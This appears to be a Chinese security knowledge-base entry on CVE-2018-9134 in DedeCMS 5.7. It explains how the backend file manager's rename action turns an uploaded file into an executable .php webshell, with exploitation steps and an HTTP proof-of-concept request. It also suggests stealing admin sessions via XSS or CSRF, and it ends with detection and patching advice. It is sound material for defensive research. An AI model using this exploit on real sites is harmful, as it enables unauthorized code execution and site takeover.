---
id: web-generic-file-upload-dedecms-v57-backend-rename-php-getshell
title: DedeCMS 5.7 后台 file_manage_control.php fmdo=rename 伪全局变量可控：把已上传任意文件重命名为 .php getshell（CVE-2018-9134）
type: scenario
domain: web
path: web/generic/file-upload
technique: dedecms-file-manager-rename-any-file-php
tags:
- php
- dedecms
- cms
- file-upload
- file-rename
- webshell
- backend
- cve-2018-9134
cve:
- CVE-2018-9134
severity: high
confidence: high
affected_versions: DedeCMS V5.7
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1467
  verified_at: '2026-12-21T10:15:38+08:00'
  notes: 已对照原文与图01-05核对：file_manage_control.php 的 fmdo=rename 分支、RenameFile 拼接 baseDir+activeDir 后直接 rename 无扩展名检查、伪全局变量可控 fmdo/oldfilename/newfilename、先上传 zip 再改名 .php 访问执行 phpinfo 均与原文一致；CVE-2018-9134 与原文标题一致，affected_versions DedeCMS V5.7 原文明确；与 V6 fmdo=upload 卡（版本/分支/sink 不同）并列保留理由成立。
url: /docs/web/generic/file-upload/web-generic-file-upload-dedecms-v57-backend-rename-php-getshell/
draft: false
kb_aliases:
- DedeCMS 任意文件重命名
- fmdo=rename 改后缀
- file_manage_control.php rename
- DedeCMS 5.7 CVE-2018-9134
- 后台重命名 getshell
---

## 一句话结论

DedeCMS V5.7 后台文件式管理器的重命名分支 `dede/file_manage_control.php?fmdo=rename&oldfilename=<旧路径>&newfilename=<新路径>` 对 `$newfilename` 不做扩展名过滤，且 DedeCMS 的伪全局变量注册使 `$fmdo`/`$oldfilename`/`$newfilename` 可由请求参数直接赋值；已登录后台的管理员会话可先在前台任意上传点上传一个任意后缀文件（如内容为 PHP 代码的 zip），再把它重命名为 `.php`，访问即获得 WebShell（CVE-2018-9134）。

## 原理

- **入口与鉴权**：`dede/file_manage_control.php` 顶部 `CheckPurview('plus_文件管理器')` 只验证后台身份，随后进入 `if($fmdo=="rename") { $fmm->RenameFile($oldfilename, $newfilename); }`。
- **伪全局变量注册**：DedeCMS 把请求参数注册为全局变量（伪全局变量注册机制），而该文件在分支前未对 `$fmdo`、`$oldfilename`、`$newfilename` 做任何过滤，因此可通过 URL 参数直接声明/控制这三个变量。
- **RenameFile 无扩展名检查**：`dede/file_class.php` 的 `RenameFile($oldname, $newname)` 只做参数拼接——`$oldname = $this->baseDir.$this->activeDir."/".$oldname;`、`$newname = $this->baseDir.$this->activeDir."/".$newname;`——当 `newname != oldname` 且 `is_writable($oldname)` 时直接 `rename($oldname, $newname)`，不判断新旧文件扩展名。
- **为什么能 getshell**：`oldfilename` 传已上传文件的相对路径（如 `uploads/userup/1/xxx.zip`）、`newfilename` 传目标 `.php` 路径，rename 后文件落到 web 根内可被 PHP 解析的位置，内容（如 `<?php phpinfo();?>`）即被执行；由于拼接前缀是 web 根绝对路径，当 DedeCMS 不在 web 根目录时 oldfilename/newfilename 需要带上其目录名（如 `dedecms2/`），且不要用反斜杠。

## 触发条件

- 目标为 DedeCMS V5.7，后台 `/dede/` 可访问，攻击者已持有后台管理员会话（或借 CSRF/存储型 XSS 驱动管理员浏览器）。
- 存在任意前台上传点（如会员中心 → 附件管理）可上传非脚本文件，且上传目录位于 web 根内、可写。
- 目标 Web 服务器对 `.php` 正常解析，uploads 目录无独立禁止 PHP 解析的策略。
- 仅用于授权测试与防守研究。

## 利用步骤

1. 找一个前台上传点上传合法文件（例：会员中心 → 附件管理上传一个内容为 `<?php phpinfo();?>` 的 zip），从前端页面/源码拿到其相对 web 根的上传路径（如 `uploads/userup/1/<random>.zip`）。
2. 带上后台会话，构造重命名请求：`fmdo=rename`，`oldfilename=<相对路径>/uploads/userup/1/<random>.zip`，`newfilename=<相对路径>/<name>.php`。
3. 响应提示"成功更改一个文件名！"。
4. 访问 `newfilename` 对应 URL，确认 PHP 代码被执行。

## PoC

```http
GET /<dedecms_dir>/dede/file_manage_control.php?fmdo=rename&oldfilename=<dedecms_dir>/uploads/userup/1/<uploaded>.zip&newfilename=<dedecms_dir>/<shell>.php HTTP/1.1
Host: <target>
Cookie: <后台管理员会话>
```

```text
# 响应：成功更改一个文件名！
# 访问 http://<target>/<dedecms_dir>/<shell>.php -> phpinfo() 输出
```

## 变体与关联

- 同组件其他写文件分支：[[web-generic-file-upload-dedecms-v6-file-manager-unfiltered-php]]（V6 文件式管理器 `fmdo=upload` 直接落 .php）、[[web-generic-file-upload-dedecms-template-rename-php-waf-fileread]]（模板管理器上传后改名 .php）、[[web-generic-csrf-dedecms-file-manager-write-webshell]]（`file_manage_control.php` `fmdo=edit` 的 CSRF 写文件）。
- 同类"重命名/改扩展名成 .php"思路：[[code-analysis-cve-2025-22213-joomla-media-rename-copyfile-extension]]（Joomla 媒体 API 的 copyFile 扩展名校验缺失）。
- 没有后台会话时，可配合存储型 XSS 窃取管理员会话后再利用本接口（未展开）。
- 若上传目录不在 web 根，可借助 newfilename 指定 web 根内其他路径完成落地。

## 检测与防御

- 检测：Web 访问日志/后台操作日志出现 `file_manage_control.php` 的 `fmdo=rename` 且 `newfilename` 以 `.php` 等可执行后缀结尾；uploads 等目录出现新落地的 .php 文件。
- 修复：在 `file_class.php` 的 `RenameFile` 或 `file_manage_control.php` 中对 `$newfilename`/`$newname` 做扩展名白名单过滤（禁止重命名为 php 等可执行后缀）。
- 加固：后台强口令 + 二次验证；上传目录在 Web 服务器层禁止 PHP 解析；及时升级 DedeCMS 补丁版本。
